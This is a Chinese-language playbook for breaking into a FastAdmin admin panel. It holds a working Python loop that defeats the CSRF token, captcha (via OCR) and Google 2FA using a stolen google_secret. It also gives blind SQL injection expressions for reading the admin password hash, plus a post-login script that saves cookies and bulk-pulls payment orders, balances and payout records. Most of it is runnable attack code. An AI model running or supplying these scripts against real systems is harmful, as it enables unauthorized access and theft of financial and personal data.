# FastAdmin：`__token__` + 图形码 + Google 2FA 登录自动化

场景：有明文口令 + 库里的 `google_secret`，图形码需 OCR，2FA 在密码之前校验。

## 完整可用循环

```python
import requests, urllib3, base64, time, hmac, hashlib, struct, re
urllib3.disable_warnings()
from ddddocr import DdddOcr
OCR = DdddOcr(show_ad=False)

BASE = "https://目标站"
KEY  = base64.b32decode("<32位base32 google_secret>", casefold=True)

def totp(off=0):
    t = int(time.time()) // 30 + off
    h = hmac.new(KEY, struct.pack(">Q", t), hashlib.sha1).digest()
    o = h[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", h[o:o+4])[0] & 0x7FFFFFFF) % 1000000)

S = requests.Session(); S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})   # 不要在这里放 XHR 头

def attempt(off):
    # 1) GET 登录页 —— 不能带 X-Requested-With，否则回 JSON 没有 __token__
    g = S.get(BASE + "/admin/index/login", timeout=15)
    m = re.search(r'name="__token__"\s+value="([0-9a-f]+)"', g.text)
    if not m:
        return None, None
    # 2) 图形码（不要按长度过滤）
    r = S.get(BASE + "/index.php?s=/captcha&r=%.6f" % time.time(), timeout=12)
    cap = OCR.classification(r.content)
    # 3) POST —— 必须带 XHR 头才会回 JSON
    body = {"username": "admin", "password": "<明文>", "captcha": cap,
            "google_code": totp(off), "keeplogin": "1", "__token__": m.group(1)}
    rr = S.post(BASE + "/admin/index/login", data=body, timeout=15,
                headers={"X-Requested-With": "XMLHttpRequest"})
    try:
        return rr.json(), cap
    except Exception:
        return None, cap

for off in [0] + list(range(-1, -11, -1)) + list(range(1, 11)):
    j, cap = attempt(off)
    if not j:
        continue
    print("off=%3d cap=%-5s -> %s %s" % (off, cap, j.get("code"), j.get("msg")))
    if j.get("code") == 1:
        open("cookie.txt", "w").write(
            "; ".join("%s=%s" % (k, v) for k, v in S.cookies.get_dict().items()))
        break
```

成功返回：`{"code":1,"msg":"登录成功!","data":{"id":1,"username":"admin"}}`

## 报错 → 真实原因对照

| 返回 | 真实原因 | 处置 |
|------|----------|------|
| `__token__不能为空` | GET 带了 XHR 头，页面是 JSON，token 没取到 | 去掉 GET 的 XHR 头 |
| `验证码错误!` | 图形码 OCR 错 | 换一张重试，**不要**按长度过滤 |
| `谷歌验证码不正确` | 2FA 错，**或密码错**（2FA 先于密码校验） | 先回库核对 password/salt |
| Read timeout | 频率过高 | 加 sleep 重试 |
| 回 HTML `<!DOCTYPE html>` | POST 缺 XHR 头 | 补 `X-Requested-With: XMLHttpRequest` |

## 判密码是否被轮换（盲注场景）

```python
# 错：hex 字面量与 varchar 比较受字符集影响，会假阴性
num("(select count(*) from fa_admin where username=0x61646d696e and password=0x<旧hash>)")
# 对：把字符串逐字符取回来比
s("(select password from fa_admin where username=0x61646d696e)")
# 或同类型表达式比较
num("(select count(*) from fa_admin where username=0x61646d696e "
    "and password=md5(concat('明文','<salt>')))")
```

同时可查：`google_status`（1 = 2FA 开启）、`loginfailure`（0 无意义，2FA 阶段失败不计数）。

## 时间窗 / 时钟

```python
import email.utils, datetime, requests
r = requests.get(BASE + "/admin/index/login", verify=False)
srv = email.utils.parsedate_to_datetime(r.headers["Date"])
diff = (srv - datetime.datetime.now(datetime.timezone.utc)).total_seconds()
print("offset =", round(diff / 30))
```

TOTP 自检（RFC 6238，secret=`12345678901234567890`，base32 = `GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ`）：

- T=59 → 94287082
- T=1111111109 → 07081804
- T=1234567890 → 89005924

（均 8 位；注意传的是 `T//30` 作为计数器。）三个都对 = 算法没问题，失败必是别的原因
（密码/白名单/字段名），别去怀疑密钥轮换。

## 登录后：资金面枚举骨架

```python
import re
CK = open("cookie.txt").read().strip()
S = requests.Session(); S.verify = False
S.headers.update({"Cookie": CK, "X-Requested-With": "XMLHttpRequest"})

# 1) 菜单反推资金页
d = S.get(BASE + "/admin/index/index").text
urls = sorted(set(re.findall(r'href="(/admin/[a-zA-Z0-9_./?=]+)"', d)))
money = [u for u in urls if any(k in u.lower() for k in
         ["alipay","money","cash","withdraw","order","finance",
          "balance","settle","pay","channel"])]

# 2) 表格接口分页拉全 + 按 id 去重
def d(x):
    try: return float(str(x).replace(",", ""))
    except: return 0.0

def pull(path, page=2000):
    rows, seen, off, total = [], {}, 0, None
    while True:
        j = S.get(BASE + path, params={"limit": page, "offset": off}, timeout=120).json()
        total = j.get("total", 0) if total is None else total
        batch = j.get("rows") or []
        for r in batch:
            k = r.get("id") or r.get("batch_no")
            if k not in seen:
                seen[k] = r; rows.append(r)
        if not batch or len(rows) >= total:
            break
        off += len(batch)
    return total, rows      # 以 len(rows) 为准：total 会少报（案例 total=194 实返 290）
```

常用面：

| 路径 | 内容 |
|------|------|
| `/admin/alipay/config` | 通道商户表，带 `previous_day_balance` 等余额字段 |
| `/admin/alipay/app_stats/index` | 账户级今日/昨日/累计收入 |
| `/admin/alipay/transfer_batch_record` | 归集批次，`receiver_info` 指向真名群组 |
| `/admin/alipay/order` | 订单全表（可到几十万条） |
| `/admin/alipay/batch_pay` | 批量代付单（可能为空，不等于没出款） |

报数：余额存量与今日/昨日/累计流水分开列；归集按 `receiver_info` 分组求和，
最高占比的名字写进归属段。
